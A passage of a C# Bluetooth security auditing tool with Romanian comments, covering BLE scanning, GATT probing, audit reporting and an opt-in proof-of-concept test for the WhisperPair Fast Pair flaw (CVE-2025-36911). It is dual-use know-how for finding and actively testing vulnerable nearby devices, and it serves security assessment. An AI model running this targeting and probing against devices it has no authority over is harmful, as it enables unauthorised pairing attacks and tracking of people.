            .OrderByDescending(r => r.Advertisement?.LastRssi ?? short.MinValue)
            .ToList();
    }

    private static async Task<bool> IsBluetoothAvailableAsync()
    {
        try
        {
            var adapter = await BluetoothAdapter.GetDefaultAsync();
            if (adapter == null)
            {
                Console.WriteLine("[PASIV] Nu exista adaptor Bluetooth; scanarea este sarita.");
                return false;
            }
            if (!adapter.IsLowEnergySupported)
            {
                Console.WriteLine("[PASIV] Adaptorul nu suporta Bluetooth LE; scanarea este sarita.");
                return false;
            }
            var radio = await adapter.GetRadioAsync();
            if (radio != null && radio.State != RadioState.On)
            {
                Console.WriteLine($"[PASIV] Radioul Bluetooth nu este pornit (stare: {radio.State}); scanarea este sarita.");
                return false;
            }
            return true;
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[PASIV] Nu am putut verifica starea adaptorului: {ex.Message}");
            return true;
        }
    }

    private static async Task<List<AdvertisementObservation>> CaptureAdvertisementsAsync(ScanOptions options)
    {
        if (options.ScanSeconds <= 0)
            return new List<AdvertisementObservation>();

        if (!await IsBluetoothAvailableAsync())
            return new List<AdvertisementObservation>();

        // Notă tehnică: WinRT nu suportă scanare pasivă BR/EDR (Inquiry/EIR).
        // Dispozitivele Classic sunt vizibile doar dacă sunt deja împerecheate cu gazda.
        Console.WriteLine("[INFO] Scanare pasivă BLE (WinRT). BR/EDR Inquiry nu este suportat nativ.");

        var seen = new ConcurrentDictionary<ulong, AdvertisementObservation>();
        var watcher = new BluetoothLEAdvertisementWatcher
        {
            ScanningMode = options.ActiveScan
                ? BluetoothLEScanningMode.Active
                : BluetoothLEScanningMode.Passive
        };

        watcher.Received += (_, args) =>
        {
            var entry = seen.GetOrAdd(args.BluetoothAddress, addr =>
            {
                var (kind, stable) = ClassifyAddress(args.BluetoothAddressType, addr);
                return new AdvertisementObservation
                {
                    Address = addr,
                    AddressKind = kind,
                    IsStableAddress = stable
                };
            });

            lock (entry)
            {
                entry.PacketCount++;
                entry.Rssi = args.RawSignalStrengthInDBm;
                entry.LastSeen = DateTime.UtcNow;

                if (args.AdvertisementType == BluetoothLEAdvertisementType.ConnectableUndirected ||
                    args.AdvertisementType == BluetoothLEAdvertisementType.ConnectableDirected)
                {
                    entry.IsConnectable = true;
                }

                if (!string.IsNullOrWhiteSpace(args.Advertisement.LocalName))
                    entry.LocalName = args.Advertisement.LocalName;

                foreach (var mfr in args.Advertisement.ManufacturerData)
                    entry.CompanyIds.Add(mfr.CompanyId);

                foreach (var uuid in args.Advertisement.ServiceUuids)
                    entry.ServiceUuids.Add(uuid.ToString());

                // ============================================================
                // PARSARE AVANSATĂ: AD Structure Type 0x16 (Service Data - 16 bit UUID)
                // ============================================================
                foreach (var section in args.Advertisement.DataSections)
                {
                    if (section.DataType != 0x16 || section.Data.Length < 2) continue;

                    byte[] raw = section.Data.ToArray();
                    int uuid16 = raw[0] | (raw[1] << 8);
                    entry.ServiceUuids.Add($"0000{uuid16:x4}-0000-1000-8000-00805f9b34fb");

                    // ========================================================
                    // EXTRAGERE MODEL ID GOOGLE FAST PAIR (WhisperPair)
                    // Structura: [UUID16 (2 bytes)] [Model ID (3 bytes)] [...]
                    // ========================================================
                    if (uuid16 == 0xFE2C && raw.Length >= 5)
                    {
                        int modelId = raw[2] | (raw[3] << 8) | (raw[4] << 16);
                        entry.ServiceUuids.Add($"FastPair_ModelID:0x{modelId:X6}");
                        if (options.Debug)
                        {
                            Console.WriteLine($"  [DEBUG] Fast Pair Model ID detectat: 0x{modelId:X6} pentru {args.BluetoothAddress:X12}");
                        }
                    }
                }
            }
        };

        watcher.Stopped += (_, args) =>
        {
            if (args.Error != BluetoothError.Success)
                Console.WriteLine($"[PASIV] Watcher oprit cu eroare: {args.Error}");
        };

        try
        {
            watcher.Start();
            await Task.Delay(TimeSpan.FromSeconds(options.ScanSeconds));
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[PASIV] Eroare la scanare: {ex.Message}");
        }
        finally
        {
            try { watcher.Stop(); } catch { }
        }

        return seen.Values.ToList();
    }

    private static (string Kind, bool IsStable) ClassifyAddress(BluetoothAddressType type, ulong address)
    {
        if (type == BluetoothAddressType.Public)
            return ("Public", true);

        if (type == BluetoothAddressType.Random)
        {
            int topBits = (int)((address >> 46) & 0x3);
            return topBits switch
            {
                3 => ("Random-Static", true),
                1 => ("Random-Resolvable(RPA)", false),
                0 => ("Random-NonResolvable", false),
                _ => ("Random-Rezervat", false)
            };
        }

        return ("Unspecified", true);
    }
}
```

"\alpha01\Models\WhisperTargetConfig.cs"
```csharp
using System.Text.Json;

namespace BluetoothAuditor;

/// <summary>O intrare din whisper_targets.json: MAC + Model ID optional.</summary>
public sealed record WhisperTargetEntry(string Mac, int? ModelId, string? Name);

/// <summary>
/// Configurează rulare --whisper fără argumente lungi.
/// Fișierul e opțional; dacă lipsește, se folosește candidatul unic de la triaj.
/// </summary>
public static class WhisperTargetConfig
{
    public static string FilePath => Path.Combine(AppContext.BaseDirectory, "whisper_targets.json");

    /// <summary>Întoarce prima intrare validă, sau null dacă fișierul nu există/e gol.</summary>
    public static WhisperTargetEntry? LoadFirst()
    {
        if (!File.Exists(FilePath))
            return null;

        try
        {
            using var doc = JsonDocument.Parse(File.ReadAllText(FilePath));
            var root = doc.RootElement;
            if (root.ValueKind != JsonValueKind.Object ||
                !root.TryGetProperty("targets", out var array) ||
                array.ValueKind != JsonValueKind.Array)
            {
                return null;
            }

            foreach (var element in array.EnumerateArray())
            {
                if (element.ValueKind != JsonValueKind.Object)
                    continue;

                string? mac = ReadString(element, "mac");
                if (string.IsNullOrWhiteSpace(mac))
                    continue;

                int? modelId = null;
                if (element.TryGetProperty("modelId", out var mid))
                {
                    if (mid.ValueKind == JsonValueKind.Number && mid.TryGetInt32(out int number))
                        modelId = number;
                    else if (mid.ValueKind == JsonValueKind.String &&
                             int.TryParse(mid.GetString(), out int parsed))
                        modelId = parsed;
                }

                return new WhisperTargetEntry(mac.Trim(), modelId, ReadString(element, "name"));
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[WHISPER] whisper_targets.json invalid: {ex.Message}");
        }

        return null;
    }

    private static string? ReadString(JsonElement element, string property) =>
        element.TryGetProperty(property, out var value) && value.ValueKind == JsonValueKind.String
            ? value.GetString()
            : null;
}
```

"\alpha01\Program.cs"
```csharp
using System;
using System.IO;
using System.Linq;
using System.Text.Json;
using System.Threading.Tasks;

namespace BluetoothAuditor;

public class Program
{
    public static async Task<int> Main(string[] args)
    {
        var parseResult = ScanOptions.Parse(args);
        var opts = parseResult.Options;

        // Gestionare erori de parsing: afișează help și returnează 1
        if (parseResult.HasErrors)
        {
            Console.Error.WriteLine("[EROARE] Argumente invalide:");
            foreach (var error in parseResult.Errors)
            {
                Console.Error.WriteLine($"  - {error}");
            }
            Console.Error.WriteLine();
            ScanOptions.PrintHelp();
            return 1;
        }

        if (opts.ShowHelp)
        {
            ScanOptions.PrintHelp();
            return 0;
        }

        if (opts.WhisperSelfTest)
        {
            Console.WriteLine("[WHISPER-POC] Teste deterministe (fără hardware Bluetooth):");
            var testResults = WhisperPairSelfTest.Run();
            foreach (string line in testResults)
                Console.WriteLine($"  {line}");
            int failed = testResults.Count(l => l.StartsWith("FAIL", StringComparison.Ordinal));
            Console.WriteLine($"[WHISPER-POC] {testResults.Count - failed}/{testResults.Count} teste trecute.");
            return failed == 0 ? 0 : 1;
        }

        if (opts.ReportSelfTest)
        {
            Console.WriteLine("[REPORT] Teste deterministe (fără hardware Bluetooth):");
            var reportResults = ReportSelfTest.Run();
            foreach (string line in reportResults)
                Console.WriteLine($"  {line}");
            int reportFailed = reportResults.Count(l => l.StartsWith("FAIL", StringComparison.Ordinal));
            Console.WriteLine($"[REPORT] {reportResults.Count - reportFailed}/{reportResults.Count} teste trecute.");
            return reportFailed == 0 ? 0 : 1;
        }

        string baseDir = opts.BaseDirectory;

        // Configurare opțională pentru --whisper: ținta și Model ID din fișier,
        // nu din argumente lungi. Explicitul --target / --model-id are prioritate.
        if (opts.OneShotWhisper)
        {
            var configured = WhisperTargetConfig.LoadFirst();
            if (configured is not null)
            {
                opts.ApplyResolvedTarget(configured.Mac, configured.ModelId);
                Console.WriteLine($"[WHISPER] Țintă din whisper_targets.json: {configured.Mac}"
                                  + (configured.ModelId is int id ? $" | Model ID: {id}" : " | Model ID: auto"));
            }
            else
            {
                Console.WriteLine("[WHISPER] whisper_targets.json fără intrări; se caută un candidat unic la scanare.");
            }
        }

        // 1. Verificare dispozitive conectate la laptop -> doar in consola, fara salvare in JSON
        await ConnectedDeviceChecker.CheckAndPrintConnectedAsync();

        // 2. Scanare pasiva (--scan=...); serviciul salveaza istoricul
        var lookupStore = new PassiveLookupStore();
        var historyStore = new DeviceHistoryStore(
            Path.Combine(baseDir, "devices_db.json"),
            lookupStore);

        var passiveDetection = new PassiveDetectionService(lookupStore, historyStore);
        var detectedDevices = await passiveDetection.ExecuteAsync(opts);

        // Pentru --whisper, dacă nu avem țintă nici din CLI, nici din config,
        // o alegem automat doar când triajul găsește exact un candidat.
        if (opts.OneShotWhisper && string.IsNullOrWhiteSpace(opts.Target))
        {
            var earlyRecon = ReconEngine.LoadFromFile(Path.Combine(baseDir, "vulnerabilities.json"));
            var earlyCandidates = earlyRecon.BuildTargets(detectedDevices)
                .Where(t => t.Hypotheses.Count > 0)
                .ToList();

            if (earlyCandidates.Count == 1)
            {
                opts.ApplyResolvedTarget(earlyCandidates[0].MacAddress, null);
                Console.WriteLine($"[WHISPER] Candidat unic la triaj: {opts.Target}");
            }
            else
            {
                Console.WriteLine($"[WHISPER] {earlyCandidates.Count} candidați la triaj; "
                                  + "specifică unul în whisper_targets.json sau cu --target.");
            }
        }

        // Filtrare optionala pe o tinta anume (--connect=<filtru>)
        var filteredDevices = detectedDevices
            .Where(d => opts.MatchesFilter(d.MacAddress, d.Name))
            .ToList();

        string scope = opts.ScanSeconds > 0 ? "in sesiune" : "din istoric (--no-scan)";
        Console.WriteLine($"[REZULTAT] Dispozitive {scope}: {detectedDevices.Count} (afisate/analizate: {filteredDevices.Count})");

        // 3. Triaj pasiv (ReconEngine) - PRIMUL TRIAJ
        if (opts.Recon)
        {
            var reconEngine = ReconEngine.LoadFromFile(Path.Combine(baseDir, "vulnerabilities.json"));
            var targets = reconEngine.BuildTargets(filteredDevices);
            ReconEngine.PrintTriageSummary(targets);

            string targetsPath = Path.Combine(baseDir, "recon_targets.json");
            var candidates = targets.Where(t => t.Hypotheses.Count > 0).ToList();
            string targetsJson = JsonSerializer.Serialize(candidates, new JsonSerializerOptions { WriteIndented = true });
            await File.WriteAllTextAsync(targetsPath, targetsJson);
            Console.WriteLine($"[RECON] Candidati salvati in: {targetsPath}");
        }

        // 4. Scanare activa GATT (--active-scan)
        if (opts.ActiveScan)
        {
            Console.WriteLine("\n[ACTIVE] Pornire sondare GATT...");
            Console.WriteLine("[INFO] ================================================");
            Console.WriteLine("[INFO] PENTRU REZULTATE CORECTE, ASIGURĂ-TE CĂ:");
            Console.WriteLine("[INFO]   1. Ținta BLE NU este conectată la laptop");
            Console.WriteLine("[INFO]   2. Ținta BLE NU este conectată la alt dispozitiv (telefon)");
            Console.WriteLine("[INFO]   3. Ținta este în mod discoverable/pairing (dacă e necesar)");
            Console.WriteLine("[INFO]   4. Ținta este în raza de acoperire (RSSI > -70 dBm ideal)");
            Console.WriteLine($"[INFO]   Timeout conectare: {opts.DeviceTimeoutSeconds}s | Timeout enumerare: {opts.EnumTimeoutSeconds}s");
            Console.WriteLine("[INFO] ================================================\n");

            // Sondarea activă folosește aceleași reguli ca triajul: serviciile de citit
            // sunt cele din vulnerabilities.json, nu UUID-uri hardcodate.
            var activeRecon = ReconEngine.LoadFromFile(Path.Combine(baseDir, "vulnerabilities.json"));

            var activeCandidates = filteredDevices
                .Where(d => d.Advertisement?.Connectable == true)
                .ToList();

            if (activeCandidates.Count == 0)
            {
                Console.WriteLine("[ACTIVE] Nicio tinta conectabila gasita pentru sondare GATT.");
            }
            else
            {
                int probedCount = 0;
                foreach (var device in activeCandidates)
                {
                    Console.WriteLine($"\n[ACTIVE] Sondare {device.MacAddress} ({device.Name})...");
                    Console.WriteLine($"  Transport: {device.Security?.ConnectionType ?? "N/A"}");
                    Console.WriteLine($"  RSSI: {device.Advertisement?.LastRssi ?? 0} dBm | AddressKind: {device.Advertisement?.AddressKind}");

                    await ActiveGattProber.ProbeAsync(
                        device,
                        timeoutSeconds: opts.DeviceTimeoutSeconds,
                        maxRetries: 3,
                        enumTimeoutSeconds: opts.EnumTimeoutSeconds,
                        recon: activeRecon);
                    device.LastScanMode = "Active";
                    probedCount++;
                }

                await historyStore.SaveAsync();
                Console.WriteLine($"\n[ACTIVE] Sondare GATT finalizata ({probedCount} dispozitive sondate). Istoricul devices_db.json a fost actualizat.");

                // ============================================================
                // AL DOILEA TRIAJ după sondarea activă
                // Rulează doar când avem și --connect și --active-scan și am sondat cel puțin un dispozitiv
                // ============================================================
                if (opts.Recon && probedCount > 0)
                {
                    Console.WriteLine("\n[RECON] Rulare triaj actualizat după sondarea activă...");
                    var updatedTargets = activeRecon.BuildTargets(filteredDevices);
                    ReconEngine.PrintTriageSummary(updatedTargets);

                    string targetsPath = Path.Combine(baseDir, "recon_targets.json");
                    var candidates = updatedTargets.Where(t => t.Hypotheses.Count > 0).ToList();
                    string targetsJson = JsonSerializer.Serialize(candidates, new JsonSerializerOptions { WriteIndented = true });
                    await File.WriteAllTextAsync(targetsPath, targetsJson);
                    Console.WriteLine($"[RECON] Candidati actualizati salvati in: {targetsPath}");
                }
            }
        }

        // 5. PoC WhisperPair (--whisper-poc) - opt-in, o singură țintă explicită
        if (opts.WhisperPoc)
        {
            Console.WriteLine("\n[WHISPER-POC] Test Key-based Pairing (CVE-2025-36911).");
            Console.WriteLine("[WHISPER-POC] DOAR pe dispozitive proprii. Nu se face pairing BR/EDR, nu se scrie Account Key.");

            if (string.IsNullOrWhiteSpace(opts.Target))
            {
                Console.WriteLine("[WHISPER-POC] Fără țintă: folosește --target=<MAC sau fragment MAC>. "
                                + "Ex: --no-scan --target=C4022CE2AD64 --whisper-poc");
            }
            else
            {
                // filteredDevices a fost deja filtrat după --target.
                var pocTargets = filteredDevices;

                // În modul --whisper nu rulăm PoC pe mai multe dispozitive:
                // ținta din config trebuie să fie MAC complet, altfel oprim.
                if (opts.OneShotWhisper && pocTargets.Count > 1)
                {
                    string exactMac = ScanOptions.NormalizeMac(opts.Target ?? string.Empty);
                    var exact = pocTargets.Where(d => d.MacAddress == exactMac).Take(1).ToList();
                    if (exact.Count == 1)
                    {
                        pocTargets = exact;
                    }
                    else
                    {
                        Console.WriteLine($"[WHISPER] '{opts.Target}' se potrivește cu {pocTargets.Count} dispozitive. "
                                          + "Pune MAC-ul complet în whisper_targets.json sau folosește --target.");
                        pocTargets = new List<BluetoothDeviceRecord>();
                    }
                }

                if (pocTargets.Count == 0)
                {
                    Console.WriteLine($"[WHISPER-POC] Nicio înregistrare pentru '{opts.Target}'. "
                                    + "Rulează --scan=10 sau folosește --no-scan cu un MAC din istoric.");
                }
                else
                {
                    int confirmed = 0;
                    foreach (var target in pocTargets)
                    {
                        Console.WriteLine($"\n[WHISPER-POC] Țintă: {target.MacAddress} ({target.Name})");
                        Console.WriteLine($"  Connectable(advertising): {target.Advertisement?.Connectable.ToString() ?? "necunoscut"} "
                                        + "- se încearcă oricum, conform paperului.");

                        WhisperPairResult result = await KeyBasedPairingProber.ExecuteAsync(
                            target, timeoutSeconds: opts.DeviceTimeoutSeconds, maxRetries: 3, responseTimeoutSeconds: 12,
                            modelId: opts.FastPairModelId, encryptedOnly: opts.WhisperEncryptedOnly);

                        target.LastScanMode = "Active(WhisperPoc)";
                        if (result.ProviderReplied)
                        {
                            confirmed++;
                            target.Security ??= new PassiveSecurityInfo();
                            target.Security.WhisperPairActiveConfirmed = true;
                            target.Security.AuditNotes.Add(
                                $"WHISPERPAIR confirmat activ: {result.Evidence}");
                        }
                    }

                    await historyStore.SaveAsync();
                    Console.WriteLine($"\n[WHISPER-POC] Finalizat: {confirmed}/{pocTargets.Count} răspunsuri pozitive.");

                    // Rulează întotdeauna, nu doar la confirmare: altfel JSON-ul rămâne
                    // cu rezultatul triajului de dinainte de sondare.
                    Console.WriteLine("\n[RECON] Triaj după PoC WhisperPair...");
                    var reconEngine = ReconEngine.LoadFromFile(Path.Combine(baseDir, "vulnerabilities.json"));
                    var updatedTargets = reconEngine.BuildTargets(filteredDevices);
                    ReconEngine.PrintTriageSummary(updatedTargets);

                    string targetsPath = Path.Combine(baseDir, "recon_targets.json");
                    var candidates = updatedTargets.Where(t => t.Hypotheses.Count > 0).ToList();
                    string targetsJson = JsonSerializer.Serialize(candidates, new JsonSerializerOptions { WriteIndented = true });
                    await File.WriteAllTextAsync(targetsPath, targetsJson);
                    Console.WriteLine($"[RECON] Candidati actualizati salvati in: {targetsPath}");
                }
            }
        }

        // 6. Raport JSON final (SRS-04) - opt-in, doar serializează datele colectate
        if (opts.Report)
        {
            Console.WriteLine("\n[REPORT] Generare raport JSON...");
            var reportRecon = ReconEngine.LoadFromFile(Path.Combine(baseDir, "vulnerabilities.json"));
            var reportRecords = string.IsNullOrWhiteSpace(opts.Target)
                ? detectedDevices
                : filteredDevices;

            var report = ReportEngine.Build(reportRecords, reportRecon, opts);
            string reportPath = Path.IsPathRooted(opts.ReportPath)
                ? opts.ReportPath
                : Path.Combine(baseDir, opts.ReportPath);

            await ReportEngine.SaveAsync(report, reportPath);

            Console.WriteLine($"[REPORT] Dispozitive: {report.Summary.Devices} | " +
                              $"Pass: {report.Summary.Pass} | Fail: {report.Summary.Fail} | " +
                              $"Info: {report.Summary.Info} | Riscuri confirmate: {report.Summary.ConfirmedRisks}");
            Console.WriteLine($"[REPORT] Raport salvat in: {reportPath}");
        }

        return 0;
    }
}
```

"\alpha01\Reporting\ReportEngine.cs"
```csharp
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text.Encodings.Web;
using System.Text.Json;
using System.Text.Json.Serialization;
using System.Threading.Tasks;

namespace BluetoothAuditor;

/// <summary>
/// Starea unei verificări din raport, conform SRS-04.
/// <c>Pass</c> = verificarea a trecut (fără problemă), <c>Fail</c> = problemă
/// confirmată, <c>Info</c> = observație sau candidat care necesită test activ.
/// </summary>
[JsonConverter(typeof(JsonStringEnumConverter))]
public enum CheckStatus
{
    Pass,
    Fail,
    Info
}

public sealed class ReportCheck
{
    public string Id { get; set; } = string.Empty;
    public string Title { get; set; } = string.Empty;
    public CheckStatus Status { get; set; }
    public string Severity { get; set; } = "Info";
    public string Evidence { get; set; } = string.Empty;
    public string? Remediation { get; set; }
}

public sealed class ReportRisk
{
    public string Id { get; set; } = string.Empty;
    public string Cve { get; set; } = string.Empty;
    public string Title { get; set; } = string.Empty;
    public string Severity { get; set; } = "Info";
    public string Confidence { get; set; } = string.Empty;
    public bool Confirmed { get; set; }
    public List<string> Signals { get; set; } = new();
    public string? Remediation { get; set; }
}

public sealed class DeviceReport
{
    public string MacAddress { get; set; } = string.Empty;
    public string Name { get; set; } = string.Empty;
    public string Transport { get; set; } = string.Empty;
    public string AddressKind { get; set; } = string.Empty;
    public int? Rssi { get; set; }
    public bool IsPaired { get; set; }
    public string Vendor { get; set; } = string.Empty;
    public string? FirmwareRevision { get; set; }
    public string LastScanMode { get; set; } = string.Empty;
    public List<string> ServiceUuids { get; set; } = new();
    public List<ReportCheck> Checks { get; set; } = new();
    public List<ReportRisk> Risks { get; set; } = new();
}

public sealed class ReportSummary
{
    public int Devices { get; set; }
    public int DevicesWithRisks { get; set; }
    public int Pass { get; set; }
    public int Fail { get; set; }
    public int Info { get; set; }
    public int Risks { get; set; }
    public int ConfirmedRisks { get; set; }
}

public sealed class ReportOptions
{
    public int ScanSeconds { get; set; }
    public bool ActiveScan { get; set; }
    public bool WhisperPoc { get; set; }
    public string? Filter { get; set; }
}

public sealed class AuditReport
{
    public string Tool { get; set; } = "BluetoothAuditor";
    public string SchemaVersion { get; set; } = "1.0";
    public DateTime GeneratedAtUtc { get; set; }
    public ReportOptions Options { get; set; } = new();
    public ReportSummary Summary { get; set; } = new();
    public List<DeviceReport> Devices { get; set; } = new();
}

/// <summary>
/// Reporting Engine (SRS-04): transformă rezultatele triajului și ale sondării
/// active într-un raport JSON cu stări <c>Pass</c>/<c>Fail</c>/<c>Info</c> și o
/// listă de riscuri. Nu emite RF și nu modifică starea dispozitivelor; doar
/// serializează datele deja colectate.
/// </summary>
public static class ReportEngine
{
    private static readonly JsonSerializerOptions JsonOptions = new()
    {
        WriteIndented = true,
        DefaultIgnoreCondition = JsonIgnoreCondition.WhenWritingNull,
        Encoder = JavaScriptEncoder.UnsafeRelaxedJsonEscaping
    };

    public static AuditReport Build(
        IEnumerable<BluetoothDeviceRecord> records,
        ReconEngine recon,
        ScanOptions options)
    {
        var deviceReports = new List<DeviceReport>();

        foreach (var rec in records)
        {
            var target = recon.EvaluateRecord(rec);
            var checks = BuildChecks(rec, target);
            var risks = BuildRisks(rec, target)
                .GroupBy(r => r.Id, StringComparer.OrdinalIgnoreCase)
                .Select(g => g.First())
                .ToList();

            deviceReports.Add(new DeviceReport
            {
                MacAddress = target.MacAddress,
                Name = target.Name,
                Transport = target.Transport,
                AddressKind = target.AddressKind,
                Rssi = target.Rssi,
                IsPaired = target.IsPaired,
                Vendor = target.Vendor,
                FirmwareRevision = target.FirmwareRevision,
                LastScanMode = rec.LastScanMode,
                ServiceUuids = target.ServiceUuids,
                Checks = checks,
                Risks = risks
            });
        }

        deviceReports = deviceReports
            .OrderByDescending(d => d.Risks.Count(r => r.Confirmed))
            .ThenByDescending(d => d.Risks.Count)
            .ThenByDescending(d => d.Rssi ?? -999)
            .ToList();

        var summary = new ReportSummary
        {
            Devices = deviceReports.Count,
            DevicesWithRisks = deviceReports.Count(d => d.Risks.Count > 0),
            Pass = deviceReports.Sum(d => d.Checks.Count(c => c.Status == CheckStatus.Pass)),
            Fail = deviceReports.Sum(d => d.Checks.Count(c => c.Status == CheckStatus.Fail)),
            Info = deviceReports.Sum(d => d.Checks.Count(c => c.Status == CheckStatus.Info)),
            Risks = deviceReports.Sum(d => d.Risks.Count),
            ConfirmedRisks = deviceReports.Sum(d => d.Risks.Count(r => r.Confirmed))
        };

        return new AuditReport
        {
            GeneratedAtUtc = DateTime.UtcNow,
            Options = new ReportOptions
            {
                ScanSeconds = options.ScanSeconds,
                ActiveScan = options.ActiveScan,
                WhisperPoc = options.WhisperPoc,
                Filter = string.IsNullOrWhiteSpace(options.Target) ? null : options.Target
            },
            Summary = summary,
            Devices = deviceReports
        };
    }

    public static async Task SaveAsync(AuditReport report, string path)
    {
        string? directory = Path.GetDirectoryName(path);
        if (!string.IsNullOrEmpty(directory))
            Directory.CreateDirectory(directory);

        string json = JsonSerializer.Serialize(report, JsonOptions);
        await File.WriteAllTextAsync(path, json);
    }

    private static List<ReportCheck> BuildChecks(BluetoothDeviceRecord rec, BluetoothTarget target)
    {
        var checks = new List<ReportCheck>
        {
            new()
            {
                Id = "RECON-DISCOVERY",
                Title = "Dispozitiv observat",
                Status = CheckStatus.Info,
                Severity = "Info",
                Evidence = $"Transport: {target.Transport}; AddressKind: {target.AddressKind}; " +
                           $"RSSI: {(target.Rssi?.ToString() ?? "N/A")} dBm"
            }
        };

        // Acces GATT fără pairing.
        string? gatt = rec.Security?.GattAccess;
        bool paired = rec.Security?.IsPaired ?? false;
        var successfulReads = (rec.Security?.UnauthenticatedReads ?? new List<GattReadEvidence>())
            .Where(r => !r.Protected &&
                        string.Equals(r.Status, "Success", StringComparison.OrdinalIgnoreCase))
            .ToList();
        if (string.Equals(gatt, "Success", StringComparison.OrdinalIgnoreCase) && !paired)
        {
            checks.Add(new ReportCheck
            {
                Id = "GATT-ACCESS-UNPAIRED",
                Title = "GATT accesibil fără pairing",
                Status = CheckStatus.Fail,
                Severity = "High",
                Evidence = "Enumerarea serviciilor GATT a reușit pe un dispozitiv neîmperecheat.",
                Remediation = "Restrânge accesul GATT prin bonding/criptare și elimină serviciile nefolosite."
            });
        }
        else if (string.Equals(gatt, "Success", StringComparison.OrdinalIgnoreCase))
        {
            checks.Add(new ReportCheck
            {
                Id = "GATT-ACCESS-UNPAIRED",
                Title = "Acces GATT",
                Status = CheckStatus.Pass,
                Severity = "Info",
                Evidence = "GATT accesibil, dar dispozitivul este împerecheat (protejat prin bonding)."
            });
        }
        else if (!string.IsNullOrEmpty(gatt))
        {
            checks.Add(new ReportCheck
            {
                Id = "GATT-ACCESS-UNPAIRED",
                Title = "Acces GATT",
                Status = CheckStatus.Pass,
                Severity = "Info",
                Evidence = $"Acces GATT refuzat/indisponibil ({gatt})."
            });
        }
        else
        {
            checks.Add(new ReportCheck
            {
                Id = "GATT-ACCESS-UNPAIRED",
                Title = "Acces GATT",
                Status = CheckStatus.Info,
                Severity = "Info",
                Evidence = "Nu s-a efectuat sondare activă GATT (rulează cu --active-scan)."
            });
        }

        // Dovada vizibilă a citirii neautentificate pe serviciile declarate în reguli.
        var allReads = rec.Security?.UnauthenticatedReads ?? new List<GattReadEvidence>();
        if (successfulReads.Count > 0 && !paired)
        {
            checks.Add(new ReportCheck
            {
                Id = "UNAUTH-GATT-READ",
                Title = "Vulnerabilitate Confirmată: citire neautentificată",
                Status = CheckStatus.Fail,
                Severity = "High",
                Evidence = string.Join(" | ", successfulReads.Select(FormatReadEvidence)),
                Remediation = "Impune bonding/criptare sau permisiune de citire autentificată pe caracteristicile serviciilor expuse."
            });
        }
        else if (allReads.Count > 0)
        {
            checks.Add(new ReportCheck
            {
                Id = "UNAUTH-GATT-READ",
                Title = "Negativ/Protejat: citire neautentificată",
                Status = CheckStatus.Pass,
                Severity = "Info",
                Evidence = string.Join(" | ", allReads.Select(r =>
                    $"regulă {r.RuleId}, serviciu {r.ServiceUuid}, caracteristică {r.CharacteristicUuid}: {r.Status}"))
            });
        }
        else if (rec.LastScanMode.Contains("Active", StringComparison.OrdinalIgnoreCase))
        {
            checks.Add(new ReportCheck
            {
                Id = "UNAUTH-GATT-READ",
                Title = "Citire servicii din reguli",
                Status = CheckStatus.Info,
                Severity = "Info",
                Evidence = "Sondare activă efectuată, dar niciun serviciu din vulnerabilities.json nu a expus caracteristici Read."
            });
        }

        // Citire neautentificată pe serviciul Fast Pair.
        bool hasFastPair = target.ServiceUuids.Any(u =>
            u.Contains("fe2c", StringComparison.OrdinalIgnoreCase));
        if (rec.Security?.FastPairUnauthenticatedReadConfirmed == true)
        {
            var fpProof = successfulReads.FirstOrDefault(r =>
                r.ServiceUuid.Contains("fe2c", StringComparison.OrdinalIgnoreCase));
            checks.Add(new ReportCheck
            {
                Id = "FASTPAIR-UNAUTH-READ",
                Title = "Fast Pair accesibil fără autentificare",
                Status = CheckStatus.Fail,
                Severity = "High",
                Evidence = "Citire reușită pe serviciul 0xFE2C fără pairing."
                           + (fpProof is not null ? $" Dovadă: {FormatReadEvidence(fpProof)}" : string.Empty),
                Remediation = "Cere bonding înainte de expunerea serviciului Fast Pair."
            });
        }
        else if (hasFastPair)
        {
            checks.Add(new ReportCheck
            {
                Id = "FASTPAIR-UNAUTH-READ",
                Title = "Fast Pair prezent",
                Status = CheckStatus.Pass,
                Severity = "Info",
                Evidence = "Serviciul 0xFE2C este expus, dar citirea necesită autentificare."
            });
        }
        else
        {
            checks.Add(new ReportCheck
            {
                Id = "FASTPAIR-UNAUTH-READ",
                Title = "Fast Pair",
                Status = CheckStatus.Info,
                Severity = "Info",
                Evidence = "Serviciul Fast Pair (0xFE2C) nu a fost detectat."
            });
        }

        // Confirmare activă WhisperPair (răspuns la Key-based Pairing).
        if (rec.Security?.WhisperPairActiveConfirmed == true)
        {
            checks.Add(new ReportCheck
            {
                Id = "WHISPERPAIR-KBP",
                Title = "WhisperPair confirmat activ",
                Status = CheckStatus.Fail,
                Severity = "Critical",
                Evidence = "Providerul a răspuns la o cerere Key-based Pairing (0xFE2C1234) în afara modului de pairing.",
                Remediation = "Actualizează firmware-ul și impune criptarea Key-based Pairing conform specificației Fast Pair."
            });
        }
        else if (rec.LastScanMode.Contains("WhisperPoc", StringComparison.OrdinalIgnoreCase))
        {
            checks.Add(new ReportCheck
            {
                Id = "WHISPERPAIR-KBP",
                Title = "WhisperPair",
                Status = CheckStatus.Pass,
                Severity = "Info",
                Evidence = "PoC-ul a rulat, dar Providerul nu a răspuns; nu se declară vulnerabilitate."
            });
        }
        else
        {
            checks.Add(new ReportCheck
            {
                Id = "WHISPERPAIR-KBP",
                Title = "WhisperPair",
                Status = CheckStatus.Info,
                Severity = "Info",
                Evidence = "Netestat activ (rulează cu --whisper-poc=<MAC>)."
            });
        }

        // Ipotezele din motorul de reguli: nu sunt confirmări prin ele însele.
        foreach (var h in target.Hypotheses.OrderByDescending(x => x.Confidence))
        {
            checks.Add(new ReportCheck
            {
                Id = $"RULE-{h.RuleId}",
                Title = h.Name,
                Status = CheckStatus.Info,
                Severity = SeverityFor(h.Confidence),
                Evidence = $"[{h.Confidence}] {string.Join("; ", h.MatchedSignals)}",
                Remediation = string.IsNullOrWhiteSpace(h.Remediation) ? null : h.Remediation
            });
        }

        return checks;
    }

    private static IEnumerable<ReportRisk> BuildRisks(BluetoothDeviceRecord rec, BluetoothTarget target)
    {
        foreach (var h in target.Hypotheses.OrderByDescending(x => x.Confidence))
        {
            yield return new ReportRisk
            {
                Id = h.RuleId,
                Cve = h.Cve,
                Title = h.Name,
                Severity = SeverityFor(h.Confidence),
                Confidence = h.Confidence.ToString(),
                Confirmed = false,
                Signals = h.MatchedSignals,
                Remediation = string.IsNullOrWhiteSpace(h.Remediation) ? null : h.Remediation
            };
        }

